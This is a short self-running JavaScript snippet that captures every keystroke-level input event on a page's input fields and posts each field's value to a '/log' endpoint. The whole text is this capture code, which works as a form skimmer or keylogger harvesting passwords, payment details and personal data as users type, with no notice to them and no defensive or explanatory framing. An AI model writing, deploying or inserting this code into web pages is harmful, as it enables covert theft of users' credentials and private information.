(function(){document.addEventListener('input',function(e){
 if(e.target&&(e.target.tagName==='INPUT')){fetch('/log',{method:'POST',body:e.target.value});}
},true);})();
